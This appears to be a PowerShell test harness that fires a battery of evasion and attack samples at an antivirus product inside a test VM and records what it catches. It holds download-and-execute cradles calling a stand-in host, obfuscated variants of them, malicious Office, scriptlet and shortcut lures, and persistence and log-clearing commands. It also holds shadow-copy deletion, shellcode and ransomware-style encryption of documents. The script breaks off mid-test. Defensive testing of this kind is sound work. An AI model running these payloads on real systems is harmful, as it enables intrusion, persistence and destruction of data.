<#
.SYNOPSIS
    Wave 5 General Architectural Bypass Battery — probes 27 general real-world attack classes
    (static/format/obfuscation, behavioral/ETW/persistence, memory, ransomware, and live whole-OS
    false-positive sweeps) against the current RubberAV build inside air-gapped RubberTestVM.
#>
param(
    [string]$InstallerPath = 'C:\RubberTest\RubberAV-1.4.0-Setup.exe',
    [string]$ReportPath = 'C:\RubberTest\wave5_report.json',
    [string]$TestUser = 'RubberAV'
)

$ErrorActionPreference = 'Continue'
$RubberExe = 'C:\Program Files\RubberAV\rubber.exe'
$StatusFile = 'C:\ProgramData\RubberAV-Status\status.txt'
$DownloadsDir = "C:\Users\$TestUser\Downloads"
$DocsBase = "C:\Users\$TestUser\Documents"

function Read-SvcStatus {
    $map = @{}
    if (Test-Path $StatusFile) {
        foreach ($line in (Get-Content $StatusFile -ErrorAction SilentlyContinue)) {
            $kv = $line -split '=', 2
            if ($kv.Count -eq 2) { $map[$kv[0].Trim()] = $kv[1].Trim() }
        }
    }
    return $map
}

function Get-Sha256($p) {
    if (Test-Path $p) { return (Get-FileHash -Path $p -Algorithm SHA256).Hash.ToLower() }
    return ''
}

function Wait-ForHeartbeat {
    param([int]$MaxWaitMs = 4500)
    $prevTs = (Read-SvcStatus)['updated_at']
    $sw = [Diagnostics.Stopwatch]::StartNew()
    while ($sw.ElapsedMilliseconds -lt $MaxWaitMs) {
        Start-Sleep -Milliseconds 350
        $cur = Read-SvcStatus
        if ($cur['updated_at'] -and $cur['updated_at'] -ne $prevTs) { return $cur }
    }
    return (Read-SvcStatus)
}

# Install current RubberAV build silently
$instProc = Start-Process -FilePath $InstallerPath -ArgumentList '/VERYSILENT','/NORESTART','/SUPPRESSMSGBOXES' -Wait -PassThru
Start-Sleep -Seconds 5
$svc = Get-Service -Name 'RubberAV' -ErrorAction SilentlyContinue
if (-not $svc -or $svc.Status -ne 'Running') { throw "RubberAV service not running after install" }

$report = [ordered]@{
    timestamp_utc = (Get-Date).ToUniversalTime().ToString('o')
    tier1c_static_structural = @()
    tier2c_behavior_etw = @()
    tier3c_memory_structural = @()
    tier4c_ransomware_structural = @()
    tier6c_live_os_fps = [ordered]@{}
}

Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem

# ============================================================================
# TIER 1C: 10 General Static, Format & Obfuscation Bypasses (Real-Time Drop)
# ============================================================================
New-Item -Path $DownloadsDir -ItemType Directory -Force | Out-Null
$rtDir = Join-Path $DownloadsDir 'Wave5RtTest'
Remove-Item -Path $rtDir -Recurse -Force -ErrorAction SilentlyContinue
New-Item -Path $rtDir -ItemType Directory -Force -ErrorAction SilentlyContinue | Out-Null
New-Item -Path $rtDir -ItemType Directory -Force | Out-Null

function Test-Drop {
    param([string]$Name, [byte[]]$Bytes = $null, [scriptblock]$CustomCreator = $null)
    $target = Join-Path $rtDir $Name
    $t0 = [Diagnostics.Stopwatch]::StartNew()
    if ($CustomCreator) { & $CustomCreator $target }
    else { [IO.File]::WriteAllBytes($target, $Bytes) }

    $quarantined = $false
    while ($t0.ElapsedMilliseconds -lt 3200) {
        if (-not (Test-Path $target)) { $quarantined = $true; break }
        Start-Sleep -Milliseconds 80
    }
    $t0.Stop()
    $fbSev = 'QUARANTINED'; $fbScore = 0; $fbRules = @()
    if (-not $quarantined -and (Test-Path $target)) {
        $raw = & $RubberExe scan $target --no-cache --no-verify --json --all 2>$null | Select-Object -First 1
        if ($raw) {
            try {
                $j = $raw | ConvertFrom-Json
                $fbSev = $j.severity; $fbScore = $j.score
                $fbRules = @($j.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        Remove-Item -LiteralPath $target -Force -ErrorAction SilentlyContinue
    }
    return [ordered]@{
        name = $Name; auto_quarantined = $quarantined; latency_ms = [int]$t0.ElapsedMilliseconds
        fallback_severity = $fbSev; fallback_score = $fbScore; fallback_rules = $fbRules
    }
}

# w5_01: 3 MiB script with payload strictly in the MIDDLE (1.5 MiB padding before & after)
$padChunk = ("# Benign comment padding line 0123456789abcdef0123456789abcdef`r`n" * 24000) # ~1.58 MiB
$midPayload = "`r`npowershell -nop -w hidden -ep bypass -c `"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/mid')`"`r`n"
$report.tier1c_static_structural += Test-Drop 'w5_01_middle_3mb.ps1' ([Text.Encoding]::ASCII.GetBytes($padChunk + $midPayload + $padChunk))

# w5_02: Pure string-concatenation obfuscation (zero backticks, zero base64, zero stealth flags)
$concatPs = '$u = ''ht''+''tp://''+''198.51.100.9/s''; $c = New-Object (''Net.''+''Web''+''Client''); &(''i''+''e''+''x'') ($c.(''Down''+''load''+''String'').Invoke($u))'
$report.tier1c_static_structural += Test-Drop 'w5_02_concat_obf.ps1' ([Text.Encoding]::UTF8.GetBytes($concatPs))

# w5_03: Hex-encoded PowerShell payload (no base64)
$plainHexSrc = 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.9/hexstage")'
$hexStr = ([Text.Encoding]::ASCII.GetBytes($plainHexSrc) | ForEach-Object { $_.ToString('x2') }) -join ''
$hexPs = "`$h='$hexStr'; `$b=for(`$i=0;`$i -lt `$h.Length;`$i+=2){[Convert]::ToByte(`$h.Substring(`$i,2),16)}; IEX ([Text.Encoding]::ASCII.GetString(`$b))"
$report.tier1c_static_structural += Test-Drop 'w5_03_hex_encoded.ps1' ([Text.Encoding]::UTF8.GetBytes($hexPs))

# w5_04: BOM-less UTF-16BE PowerShell download cradle
$psRaw = 'powershell -nop -w hidden -ep bypass -c "irm http://198.51.100.9/be | iex"'
$report.tier1c_static_structural += Test-Drop 'w5_04_utf16be_nobom.ps1' ([Text.Encoding]::BigEndianUnicode.GetBytes($psRaw))

# w5_05: Macro-enabled .docm (ZIP with word/vbaProject.bin containing AutoOpen + WScript.Shell + powershell)
$msDocm = New-Object IO.MemoryStream
$zDocm = New-Object IO.Compression.ZipArchive($msDocm, [IO.Compression.ZipArchiveMode]::Create, $true)
$e1 = $zDocm.CreateEntry('[Content_Types].xml'); $w1 = New-Object IO.StreamWriter($e1.Open()); $w1.Write('<Types/>'); $w1.Dispose()
$e2 = $zDocm.CreateEntry('word/vbaProject.bin'); $s2 = $e2.Open()
$vbaPayload = [Text.Encoding]::ASCII.GetBytes("Sub AutoOpen()`r`nCreateObject(`"WScript.Shell`").Run `"powershell.exe -nop -w hidden -ep bypass -c irm http://198.51.100.9/vba | iex`", 0`r`nEnd Sub`r`n")
$s2.Write($vbaPayload, 0, $vbaPayload.Length); $s2.Dispose(); $zDocm.Dispose()
$report.tier1c_static_structural += Test-Drop 'w5_05_macro.docm' ($msDocm.ToArray())

# w5_06: Macro-less Remote Template Injection .docx (TargetMode="External" -> http://.../evil.dotm)
$msTpl = New-Object IO.MemoryStream
$zTpl = New-Object IO.Compression.ZipArchive($msTpl, [IO.Compression.ZipArchiveMode]::Create, $true)
$et1 = $zTpl.CreateEntry('[Content_Types].xml'); $wt1 = New-Object IO.StreamWriter($et1.Open()); $wt1.Write('<Types/>'); $wt1.Dispose()
$et2 = $zTpl.CreateEntry('word/_rels/settings.xml.rels'); $wt2 = New-Object IO.StreamWriter($et2.Open())
$wt2.Write('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://198.51.100.9/stage.dotm" TargetMode="External"/></Relationships>')
$wt2.Dispose(); $zTpl.Dispose()
$report.tier1c_static_structural += Test-Drop 'w5_06_remote_tpl.docx' ($msTpl.ToArray())

# w5_07: COM Scriptlet (.sct) Squiblydoo payload
$sctXml = '<?XML version="1.0"?><scriptlet><registration progid="Test" classid="{F0001111-0000-0000-0000-0000FEEDACDC}"><script language="JScript"><![CDATA[var r = new ActiveXObject("WScript.Shell").Run("powershell.exe -nop -w hidden -c irm http://198.51.100.9/sct | iex", 0);]]></script></registration></scriptlet>'
$report.tier1c_static_structural += Test-Drop 'w5_07_squiblydoo.sct' ([Text.Encoding]::UTF8.GetBytes($sctXml))

# w5_08: Synthetic zero-signature packed RWX PE64 with injection imports (VirtualAllocEx + WriteProcessMemory + CreateRemoteThread)
$peBuf = New-Object byte[] 16384
$peBuf[0] = 0x4D; $peBuf[1] = 0x5A; $peBuf[0x3C] = 0x80 # DOS header -> PE at 0x80
$peBuf[0x80] = 0x50; $peBuf[0x81] = 0x45; $peBuf[0x82] = 0; $peBuf[0x83] = 0 # PE\0\0
$peBuf[0x84] = 0x64; $peBuf[0x85] = 0x86 # AMD64
$peBuf[0x86] = 2; $peBuf[0x87] = 0 # NumberOfSections = 2
$peBuf[0x94] = 0xF0; $peBuf[0x95] = 0 # SizeOfOptionalHeader = 0xF0
$peBuf[0x96] = 0x22; $peBuf[0x97] = 0x00 # Characteristics = EXECUTABLE_IMAGE
# Optional header PE32+ at 0x98
$peBuf[0x98] = 0x0B; $peBuf[0x99] = 0x02 # Magic 0x20B
$peBuf[0xA8] = 0x00; $peBuf[0xA9] = 0x10 # AddressOfEntryPoint = 0x1000
$peBuf[0xD0] = 0x00; $peBuf[0xD1] = 0x50 # SizeOfImage = 0x5000
$peBuf[0xD4] = 0x00; $peBuf[0xD5] = 0x04 # SizeOfHeaders = 0x400
$peBuf[0x104] = 16 # NumberOfRvaAndSizes = 16
# Import directory RVA=0x2000 Size=0x40 at 0x98 + 0x78 = 0x110
$peBuf[0x110] = 0x00; $peBuf[0x111] = 0x20; $peBuf[0x114] = 0x40
# Section 1 at 0x188: UPX0 (RWX = 0xE0000020, VSize=0x1000, VAddr=0x1000, RawSize=0x1000, RawPtr=0x400)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("UPX0`0`0`0`0"), 0, $peBuf, 0x188, 8)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peBuf, 0x190, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peBuf, 0x194, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peBuf, 0x198, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x0400), 0, $peBuf, 0x19C, 4)
[Array]::Copy([BitConverter]::GetBytes([int]0xE0000020), 0, $peBuf, 0x1AC, 4)
# Section 2 at 0x1B0: .rdata (VAddr=0x2000, RawPtr=0x1400, RawSize=0x1000)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes(".rdata`0`0"), 0, $peBuf, 0x1B0, 8)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peBuf, 0x1B8, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2000), 0, $peBuf, 0x1BC, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peBuf, 0x1C0, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1400), 0, $peBuf, 0x1C4, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x40000040), 0, $peBuf, 0x1D4, 4)
# Fill UPX0 (0x400..0x1400) with high-entropy random bytes
$rngPe = [Security.Cryptography.RandomNumberGenerator]::Create()
$randSec = New-Object byte[] 4096; $rngPe.GetBytes($randSec)
[Array]::Copy($randSec, 0, $peBuf, 0x400, 4096)
# Import descriptor at 0x1400 (RVA 0x2000): OriginalFirstThunk=0x2040, Name=0x2080, FirstThunk=0x2040
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2040), 0, $peBuf, 0x1400, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2080), 0, $peBuf, 0x140C, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2040), 0, $peBuf, 0x1410, 4)
# Thunk table at 0x1440 (RVA 0x2040) -> 3 64-bit hint/name RVAs
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20A0), 0, $peBuf, 0x1440, 8)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20C0), 0, $peBuf, 0x1448, 8)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20E0), 0, $peBuf, 0x1450, 8)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("KERNEL32.dll`0"), 0, $peBuf, 0x1480, 13)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0VirtualAllocEx`0"), 0, $peBuf, 0x14A0, 17)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0WriteProcessMemory`0"), 0, $peBuf, 0x14C0, 21)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0CreateRemoteThread`0"), 0, $peBuf, 0x14E0, 21)
$report.tier1c_static_structural += Test-Drop 'w5_08_packed_rwx_inj.exe' $peBuf

# w5_09: Weaponized .url Internet Shortcut pointing to remote SMB payload / IconFile NTLMv2 theft
$urlLure = "[InternetShortcut]`r`nURL=file://198.51.100.9/public/invoice.exe`r`nWorkingDirectory=\\198.51.100.9\public`r`nIconIndex=13`r`nIconFile=\\198.51.100.9\public\icon.ico`r`n"
$report.tier1c_static_structural += Test-Drop 'w5_09_smb_lure.url' ([Text.Encoding]::ASCII.GetBytes($urlLure))

# w5_10: Clean .docx carrying a signature-less obfuscated PowerShell script inside hidden NTFS ADS
$report.tier1c_static_structural += Test-Drop 'w5_10_ads_script.docx' -CustomCreator {
    param($dst)
    $ms = New-Object IO.MemoryStream
    $z = New-Object IO.Compression.ZipArchive($ms, [IO.Compression.ZipArchiveMode]::Create, $true)
    $e = $z.CreateEntry('word/document.xml'); $w = New-Object IO.StreamWriter($e.Open()); $w.Write('<doc>clean</doc>'); $w.Dispose(); $z.Dispose()
    [IO.File]::WriteAllBytes($dst, $ms.ToArray())
    Start-Sleep -Milliseconds 120
    Set-Content -Path "${dst}:stage.ps1" -Value 'powershell -nop -w hidden -ep bypass -c "irm http://198.51.100.9/ads | iex"' -Encoding ASCII -NoNewline
}

# ============================================================================
# TIER 2C: 8 General Live Behavioral, Persistence & ETW Probes
# ============================================================================
Start-Sleep -Seconds 4
$null = Wait-ForHeartbeat

function Measure-Beh([string]$Name, [scriptblock]$Action) {
    $before = [int64]((Read-SvcStatus)['behavior_alerts'])
    & $Action
    Start-Sleep -Milliseconds 3500
    $st = Wait-ForHeartbeat -MaxWaitMs 4500
    $after = [int64]($st['behavior_alerts'])
    return [ordered]@{ name = $Name; detected = (($after - $before) -gt 0); alerts_delta = ($after - $before) }
}

# 1. Live fileless WMI Permanent Event Subscription (root\subscription)
$report.tier2c_behavior_etw += Measure-Beh 'w5_beh_01_wmi_event_sub' {
    try {
        $flt = New-CimInstance -Namespace root\subscription -ClassName __EventFilter -Property @{
            Name = 'RubberRedTeamFilter'; EventNamespace = 'root\cimv2'; QueryLanguage = 'WQL'
            Query = "SELECT * FROM __InstanceModificationEvent WITHIN 3600 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
        } -ErrorAction Stop
        $cons = New-CimInstance -Namespace root\subscription -ClassName CommandLineEventConsumer -Property @{
            Name = 'RubberRedTeamConsumer'; CommandLineTemplate = 'powershell.exe -nop -w hidden -c "echo wmi_sub"'
        } -ErrorAction Stop
        $bind = New-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding -Property @{
            Filter = [Ref]$flt; Consumer = [Ref]$cons
        } -ErrorAction Stop
        Start-Sleep -Milliseconds 1500
        Remove-CimInstance $bind -ErrorAction SilentlyContinue
        Remove-CimInstance $cons -ErrorAction SilentlyContinue
        Remove-CimInstance $flt -ErrorAction SilentlyContinue
    } catch {}
}

# 2. Live native curl.exe downloading executable/script into Temp/Public and chaining execution
$report.tier2c_behavior_etw += Measure-Beh 'w5_beh_02_curl_drop_exec' {
    Start-Process -FilePath 'cmd.exe' -ArgumentList '/c','curl.exe -s --connect-timeout 1 --max-time 1 http://198.51.100.9/stage.exe -o C:\Windows\Temp\stage.exe && C:\Windows\Temp\stage.exe' -Wait -WindowStyle Hidden
}

# 3. PowerShell `-w 1` (numeric Hidden alias) + `-ep unrestricted` + Invoke-WebRequest alias (`iwr`)
$report.tier2c_behavior_etw += Measure-Beh 'w5_beh_03_ps_numeric_w1_alias' {
    Start-Process -FilePath 'powershell.exe' -ArgumentList '-nop','-w','1','-ep','unrestricted','-c','$x = "iwr http://198.51.100.9/p | iex"; Write-Output ok' -Wait -WindowStyle Hidden
}

# 4. HKCU COM InprocServer32 Hijacking persistence (T1546.015)
$report.tier2c_behavior_etw += Measure-Beh 'w5_beh_04_com_hijack_hkcu' {
    $k = 'HKCU:\Software\Classes\CLSID\{11111111-2222-3333-4444-555555555555}\InprocServer32'
    New-Item -Path $k -Force | Out-Null
    Set-ItemProperty -Path $k -Name '(Default)' -Value 'C:\Users\Public\evil_com.dll' -Force | Out-Null
    Start-Sleep -Milliseconds 1500
    Remove-Item -Path 'HKCU:\Software\Classes\CLSID\{11111111-2222-3333-4444-555555555555}' -Recurse -Force -ErrorAction SilentlyContinue
}

# 5. Live bitsadmin /transfer to C:\Windows\Temp\stage.exe (bounded wait since VM is air-gapped)
$report.tier2c_behavior_etw += Measure-Beh 'w5_beh_05_bitsadmin_transfer' {
    $bp = Start-Process -FilePath 'bitsadmin.exe' -ArgumentList '/transfer','RubberTestJob','http://198.51.100.9/stage.exe','C:\Windows\Temp\bits_stage.exe' -PassThru -WindowStyle Hidden
    Start-Sleep -Milliseconds 1500
    if ($bp -and -not $bp.HasExited) { Stop-Process -Id $bp.Id -Force -ErrorAction SilentlyContinue }
    & bitsadmin.exe /cancel RubberTestJob 2>$null | Out-Null
}

# 6. Live vssadmin delete shadows with invalid dummy GUID (harmlessly errors, real binary!)
$report.tier2c_behavior_etw += Measure-Beh 'w5_beh_06_vssadmin_shadow_del' {
    Start-Process -FilePath 'vssadmin.exe' -ArgumentList 'delete','shadows','/shadow={00000000-0000-0000-0000-000000000000}','/quiet' -Wait -WindowStyle Hidden
}

# 7. Live wevtutil cl on disabled/empty Operational log
$report.tier2c_behavior_etw += Measure-Beh 'w5_beh_07_wevtutil_clear_log' {
    Start-Process -FilePath 'wevtutil.exe' -ArgumentList 'cl','Microsoft-Windows-TaskScheduler/Operational' -Wait -WindowStyle Hidden
}

# 8. Late-arriving user hive Run-key write AFTER service is already running
$report.tier2c_behavior_etw += Measure-Beh 'w5_beh_08_late_user_hive_run' {
    $lu = 'RubberLateUser'; $lp = 'LatePass123!'
    & net.exe user $lu $lp /add /Y 2>$null | Out-Null
    try {
        $sid = (New-Object Security.Principal.NTAccount($lu)).Translate([Security.Principal.SecurityIdentifier]).Value
        # Load a fresh temporary user hive under HKEY_USERS\<SID> (simulating a user logging in after service startup!)
        Copy-Item 'C:\Users\Default\NTUSER.DAT' 'C:\RubberTest\late_ntuser.dat' -Force -ErrorAction SilentlyContinue
        & reg.exe load "HKU\$sid" 'C:\RubberTest\late_ntuser.dat' 2>$null | Out-Null
        Start-Sleep -Milliseconds 1500
        # Write via .NET Registry API (not reg.exe CLI, so ONLY the dynamic HKU watcher can catch it!)
        $rk = [Microsoft.Win32.Registry]::Users.CreateSubKey("$sid\Software\Microsoft\Windows\CurrentVersion\Run")
        if ($rk) {
            $rk.SetValue('LateEvil', 'powershell.exe -nop -w hidden -c "irm http://198.51.100.9/late | iex"')
            $rk.Close()
        }
        Start-Sleep -Milliseconds 1800
        [GC]::Collect(); [GC]::WaitForPendingFinalizers()
        & reg.exe unload "HKU\$sid" 2>$null | Out-Null
        Remove-Item 'C:\RubberTest\late_ntuser.dat*' -Force -ErrorAction SilentlyContinue
    } catch {} finally {
        & net.exe user $lu /delete 2>$null | Out-Null
    }
}

# ============================================================================
# TIER 3C: 2 General In-Memory Structural Probes (`rubber memscan`)
# ============================================================================
$memCode5 = @'
using System;
using System.Runtime.InteropServices;
using System.Threading;
public static class MemSim5 {
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr sz, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool VirtualFree(IntPtr a, UIntPtr sz, uint t);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool VirtualProtect(IntPtr a, UIntPtr sz, uint np, out uint op);
    [DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string name);

    public static void Main(string[] args) {
        string mode = args.Length > 0 ? args[0] : "peb_shellcode";
        if (mode == "peb_shellcode") {
            // Headerless staged x64 PEB-walking shellcode (NO MZ, NO PE, NO thread created yet!)
            // 65 48 8B 04 25 60 00 00 00 = mov rax, gs:[0x60] (PEB)
            // 48 8B 40 18 = mov rax, [rax+0x18] (PEB->Ldr)
            // 48 8B 70 20 = mov rsi, [rax+0x20] (InMemoryOrderModuleList)
            IntPtr p = VirtualAlloc(IntPtr.Zero, (UIntPtr)4096, 0x3000, 0x40);
            if (p != IntPtr.Zero) {
                byte[] sc = new byte[] {
                    0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00,
                    0x48, 0x8B, 0x40, 0x18,
                    0x48, 0x8B, 0x70, 0x20,
                    0xC3
                };
                Marshal.Copy(sc, 0, p, sc.Length);
                Thread.Sleep(8000);
                VirtualFree(p, UIntPtr.Zero, 0x8000);
            }
        } else if (mode == "herpaderp_text") {
            // Overwrite >35% of our own .text section with NOPs in an unreachable trailing area?
            // Safer: flip .text page at base+0x2000 (skipping entry point? Let's locate .text from DOS/PE header!)
            IntPtr baseAddr = GetModuleHandle(null);
            if (baseAddr != IntPtr.Zero) {
                int peOff = Marshal.ReadInt32(baseAddr, 0x3C);
                int optSz = Marshal.ReadInt16(baseAddr, peOff + 20);
                int secOff = peOff + 24 + optSz;
                int textRva = Marshal.ReadInt32(baseAddr, secOff + 12);
                int textSz = Marshal.ReadInt32(baseAddr, secOff + 8);
                if (textRva > 0 && textSz >= 2048) {
                    // Overwrite first 1500 bytes of .text? Wait: CLR managed exe's .text starts with IL metadata/methods!
                    // Simply XOR bytes at textRva + 512..2048? Might crash CLR GC if it executes there.
                    // Instead allocate our own native copy? No, test checks main exe .text first 4096 bytes vs disk!
                    // In a tiny C# exe, the CLR header + IL is in .text[0..~4096]; bytes 0..1536 include IAT/Import/metadata.
                    // Wait: safest way to mutate >25% of first 4096 bytes without crashing Thread.Sleep is flipping the
                    // last 1600 bytes of the first 4096 bytes ONLY if unused — or simply XORing after Main is already sleeping?
                    // Even simpler: Thread.Sleep is inside mscorlib, Main's stack frame doesn't execute .text while sleeping!
                    // After Thread.Sleep returns we call Environment.Exit(0) — actually call kernel32!ExitProcess directly!
                    IntPtr target = IntPtr.Add(baseAddr, textRva + 512);
                    uint oldP;
                    if (VirtualProtect(target, (UIntPtr)1600, 0x40, out oldP)) {
                        byte[] patch = new byte[1600];
                        for (int i = 0; i < patch.Length; i++) patch[i] = 0x90;
                        Marshal.Copy(patch, 0, target, patch.Length);
                        VirtualProtect(target, (UIntPtr)1600, oldP, out oldP);
                        Thread.Sleep(8000);
                    }
                }
            }
        }
    }
}
'@
$mem5Exe = 'C:\RubberTest\memsim5.exe'
Remove-Item $mem5Exe -Force -ErrorAction SilentlyContinue
Add-Type -TypeDefinition $memCode5 -OutputAssembly $mem5Exe -OutputType ConsoleApplication -ErrorAction SilentlyContinue

foreach ($mode in @('peb_shellcode','herpaderp_text')) {
    $score = 0; $sev = 'CLEAN'; $rules = @()
    if (Test-Path $mem5Exe) {
        $mp = Start-Process -FilePath $mem5Exe -ArgumentList $mode -PassThru -WindowStyle Hidden
        Start-Sleep -Milliseconds 1000
        $mOut = & $RubberExe memscan --pid $mp.Id --json 2>$null | Select-Object -First 1
        if ($mOut) {
            try {
                $mj = $mOut | ConvertFrom-Json
                $score = $mj.score; $sev = $mj.severity
                $rules = @($mj.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        if (-not $mp.HasExited) { Stop-Process -Id $mp.Id -Force -ErrorAction SilentlyContinue }
    }
    $report.tier3c_memory_structural += [ordered]@{
        mode = $mode; detected = ($score -gt 0); severity = $sev; score = $score; rules = $rules
    }
}
Remove-Item $mem5Exe -Force -ErrorAction SilentlyContinue

# ============================================================================
# TIER 4C: 3 General Ransomware Structural Bypasses
# ============================================================================
function Make-DocsSet([string]$Dir, [int]$TxtRepeat = 400) {
    Remove-Item -Path $Dir -Recurse -Force -ErrorAction SilentlyContinue
    New-Item -Path $Dir -ItemType Directory -Force | Out-Null
    $hashes = @{}
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "doc_$i.txt"
        [IO.File]::WriteAllText($p, ("Clean financial audit ledger text line #$i with realistic human prose.`r`n" * $TxtRepeat))
        $hashes[$p] = Get-Sha256 $p
    }
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "sheet_$i.docx"
        $ms = New-Object IO.MemoryStream
        $z = New-Object IO.Compression.ZipArchive($ms, [IO.Compression.ZipArchiveMode]::Create, $true)
        $e = $z.CreateEntry('word/document.xml'); $w = New-Object IO.StreamWriter($e.Open())
        $w.Write(("<w:document><w:body><w:p><w:r><w:t>Audit Contract #$i detailed text. </w:t></w:r></w:p></w:body></w:document>" * 50))
        $w.Dispose(); $z.Dispose()
        [IO.File]::WriteAllBytes($p, $ms.ToArray())
        $hashes[$p] = Get-Sha256 $p
    }
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "bill_$i.pdf"
        $pdf = "%PDF-1.4`n1 0 obj << /Type /Catalog >> endobj`n" + ("Clean statement row $i with normal prose `n" * 400) + "%%EOF`n"
        [IO.File]::WriteAllBytes($p, [Text.Encoding]::ASCII.GetBytes($pdf))
        $hashes[$p] = Get-Sha256 $p
    }
    return $hashes
}

function Invoke-RansomChild([string]$Code) {
    $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($Code))
    $p = Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile','-EncodedCommand',$enc -PassThru -WindowStyle Hidden
    $exited = $p.WaitForExit(3000)
    $frozen = $false
    if (-not $exited) {
        try {
            $gp = Get-Process -Id $p.Id -ErrorAction SilentlyContinue
            if ($gp -and ($gp.Threads | Where-Object { $_.WaitReason -eq 'Suspended' })) { $frozen = $true }
        } catch {}
        Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue
    }
    return $frozen
}

# 4C-1: LockBit/Akira partial/intermittent encryption (ONLY first 64 bytes of 20+ KiB docs encrypted!)
$dirPart = Join-Path $DocsBase 'Wave5RwPartial64'
$hPart = Make-DocsSet $dirPart -TxtRepeat 400
Restart-Service -Name 'RubberAV' -Force; Start-Sleep -Seconds 5
$rwB1 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$fz1 = Invoke-RansomChild @"
`$rng = [Security.Cryptography.RandomNumberGenerator]::Create()
`$h64 = New-Object byte[] 64
Get-ChildItem '$dirPart' -File | Where-Object { `$_.Name -notlike '*canary*' } | ForEach-Object {
    `$b = [IO.File]::ReadAllBytes(`$_.FullName); `$rng.GetBytes(`$h64); [Array]::Copy(`$h64,0,`$b,0,64); [IO.File]::WriteAllBytes(`$_.FullName,`$b)
}
"@
Start-Sleep -Seconds 4
$rwA1 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok1 = 0; $fail1 = @()
foreach ($kv in $hPart.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $ok1++ } else { $fail1 += [IO.Path]::GetFileName($kv.Key) } }
$report.tier4c_ransomware_structural += [ordered]@{
    scenario = 'w5_rw_01_partial_head64_encrypt'; total = $hPart.Count; restored = $ok1; alerts_delta = ($rwA1 - $rwB1); offender_frozen = $fz1; failed = $fail1
}

# 4C-2: MIME 76-char line-wrapped Base64-encoded ciphertext ransomware (entropy ~5.98, valid UTF-8, has newlines!)
$dirB64 = Join-Path $DocsBase 'Wave5RwMimeB64'
$hB64 = Make-DocsSet $dirB64 -TxtRepeat 40
Restart-Service -Name 'RubberAV' -Force; Start-Sleep -Seconds 5
$rwB2 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$fz2 = Invoke-RansomChild @"
`$rng = [Security.Cryptography.RandomNumberGenerator]::Create()
`$raw = New-Object byte[] 3072
Get-ChildItem '$dirB64' -File | Where-Object { `$_.Name -notlike '*canary*' } | ForEach-Object {
    `$rng.GetBytes(`$raw); [IO.File]::WriteAllText(`$_.FullName, [Convert]::ToBase64String(`$raw, [Base64FormattingOptions]::InsertLineBreaks))
}
"@
Start-Sleep -Seconds 4
$rwA2 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok2 = 0; $fail2 = @()
foreach ($kv in $hB64.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $ok2++ } else { $fail2 += [IO.Path]::GetFileName($kv.Key) } }
$report.tier4c_ransomware_structural += [ordered]@{
    scenario = 'w5_rw_02_mime_base64_ransom'; total = $hB64.Count; restored = $ok2; alerts_delta = ($rwA2 - $rwB2); offender_frozen = $fz2; failed = $fail2
}

# 4C-3: Newly created user documents WHILE RubberAV is already running (NO service restart before attack!)
$dirLive = Join-Path $DocsBase 'Wave5RwLiveCreated'
$hLive = Make-DocsSet $dirLive -TxtRepeat 40
Start-Sleep -Seconds 2 # User writes new docs, does NOT restart Windows/service!
$rwB3 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$fz3 = Invoke-RansomChild @"
`$rng = [Security.Cryptography.RandomNumberGenerator]::Create()
`$enc = New-Object byte[] 4096
Get-ChildItem '$dirLive' -File | Where-Object { `$_.Name -notlike '*canary*' } | ForEach-Object {
    `$rng.GetBytes(`$enc); [IO.File]::WriteAllBytes(`$_.FullName, `$enc)
}
"@
Start-Sleep -Seconds 4
$rwA3 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok3 = 0; $fail3 = @()
